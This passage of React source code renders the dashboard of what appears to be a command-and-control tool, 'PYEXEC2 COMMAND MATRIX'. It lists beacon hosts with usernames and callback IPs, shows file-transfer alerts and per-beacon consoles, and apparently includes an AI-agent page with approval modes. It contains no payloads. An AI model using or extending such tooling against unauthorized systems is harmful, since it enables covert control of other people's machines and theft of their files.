  return <div className="app"><div className="ambient-grid" aria-hidden="true" /><div className="ambient-scan" aria-hidden="true" /><aside className="sidebar"><div className="brand"><div className="brand-mark"><span>P</span><i /></div><div className="brand-copy"><strong>PYEXEC2</strong><small>COMMAND MATRIX</small></div></div><div className="nav-label">OPERATIONS</div><nav>{NAV.map(([id, label, icon]) => <button key={id} className={page === id || (id === 'overview' && page === 'beacon') ? 'active' : ''} onClick={() => setPage(id)}><span>{icon}</span><em>{label}</em>{id === 'approvals' && pendingApprovalCount > 0 ? <b className="nav-badge" aria-label={`${pendingApprovalCount} 条待审批`}>{pendingApprovalCount > 99 ? '99+' : pendingApprovalCount}</b> : <i className="nav-pip" />}</button>)}</nav><div className="side-signal"><span /><span /><span /><span /><span /></div><div className="side-bottom"><div className="token-state"><span className="dot online" /> ENCRYPTED LINK</div><div className="side-role"><span>ROLE</span><strong>{session?.role || 'human'}</strong></div><div className="micro">server: {status?.workdir || '—'}</div><div className="micro">approval: {status?.approval_mode ? approvalModeLabel(status.approval_mode) : '—'}</div></div></aside><main className="main"><header className="topbar"><div className="topbar-left"><span className="hex-dot" /><div><span className="eyebrow">SECURE CONTROL PLANE</span><strong>{pageLabel}</strong></div></div><div className="top-meta"><span className="meta-chip">{beacons.filter(b => b.status === 'online').length}/{beacons.length} <small>BEACONS</small></span><span className="meta-chip">{Number(taskSummary.total || 0)} <small>TASKS</small></span><span className="meta-chip">{plugins.length} <small>PLUGINS</small></span><span className="clock">{clock}</span></div></header>{error && <Banner text={error} tone="error" />}<div className="content-shell"><KeepAlivePane active={page === 'ai-agent'}>{aiAgentElement}</KeepAlivePane>{KEEP_ALIVE_PAGE_IDS.map(id => mountedPages.has(id) ? <KeepAlivePane key={id} active={page === id}>{pageElements[id]}</KeepAlivePane> : null)}{[...mountedBeacons].map(id => { const beaconItem = beacons.find(b => b.id === id) || { id, hostname: id, status: 'offline', platform: 'unknown', protocol: '—', username: '—', remote_ip: '—' }; return <KeepAlivePane key={`beacon:${id}`} active={page === 'beacon' && selectedBeacon === id}><BeaconConsole beacon={beaconItem} plugins={plugins} listeners={listeners} onBack={goOverview} /></KeepAlivePane> })}</div><footer className="annunciator"><span className="ann-lamp" /><span>SYS // NOMINAL</span><span>UPLINK {beacons.filter(b => b.status === 'online').length}/{beacons.length}</span><span>ROLE {session?.role || 'human'}</span><span>MODE {approvalModeHudLabel(status?.approval_mode)}</span><span className="ann-right">PYEXEC2 // COMMAND MATRIX</span></footer></main>
      {(transferAlerts.length > 0 || beaconAlerts.length > 0) && <div className="beacon-toast-stack">
        {transferAlerts.map(alert => {
          const upload = alert.kind === 'file_upload'
          return <div className={`beacon-online-toast transfer-toast ${upload ? 'upload' : 'download'}`} key={alert._alert_id} role="status" aria-live="polite">
            <div className="beacon-toast-head"><span><i /> TRANSFER CHANNEL COMPLETE</span><button onClick={() => setTransferAlerts(prev => prev.filter(item => item._alert_id !== alert._alert_id))} aria-label="关闭传输成功提醒">×</button></div>
            <div className="beacon-toast-title">{upload ? '文件上传成功' : '文件下载成功'}</div>
            <div className="beacon-toast-grid">
              <div><span>传输通道</span><strong>{upload ? '上传通道' : '下载通道'}</strong></div>
              <div><span>文件</span><strong className="mono" title={alert.file_name || alert.filename || alert.artifact_id || ''}>{alert.file_name || alert.filename || alert.artifact_id || '—'}</strong></div>
              <div><span>来源 IP</span><strong className="mono">{alert.client_ip || '—'}</strong></div>
              <div><span>大小</span><strong>{formatTransferBytes(alert.file_size || alert.response_bytes || alert.content_length || 0)}</strong></div>
              <div><span>通道 Token</span><strong className="mono">{transferChannelToken(alert)}</strong></div>
              <div><span>完成时间</span><strong>{String(alert.timestamp || '').replace('T', ' ').slice(5, 19)}</strong></div>
            </div>
          </div>
        })}
        {beaconAlerts.map(alert => <div className="beacon-online-toast" key={alert._alert_id} role="status" aria-live="polite">
          <div className="beacon-toast-head"><span><i /> NEW BEACON ONLINE</span><button onClick={() => setBeaconAlerts(prev => prev.filter(item => item._alert_id !== alert._alert_id))} aria-label="关闭上线提醒">×</button></div>
          <div className="beacon-toast-title">新 Beacon 上线</div>
          <div className="beacon-toast-grid">
            <div><span>回连 IP</span><strong className="mono">{alert.remote_ip || alert.client_ip || '—'}</strong></div>
            <div><span>平台</span><strong>{alert.platform || '—'}</strong></div>
            <div><span>用户名</span><strong>{alert.username || '—'}</strong></div>
            <div><span>主机名</span><strong>{alert.hostname || '—'}</strong></div>
          </div>
        </div>)}
      </div>}
    </div>
}

export default function App() {
  return <ConfigGate><AppInner /></ConfigGate>
}
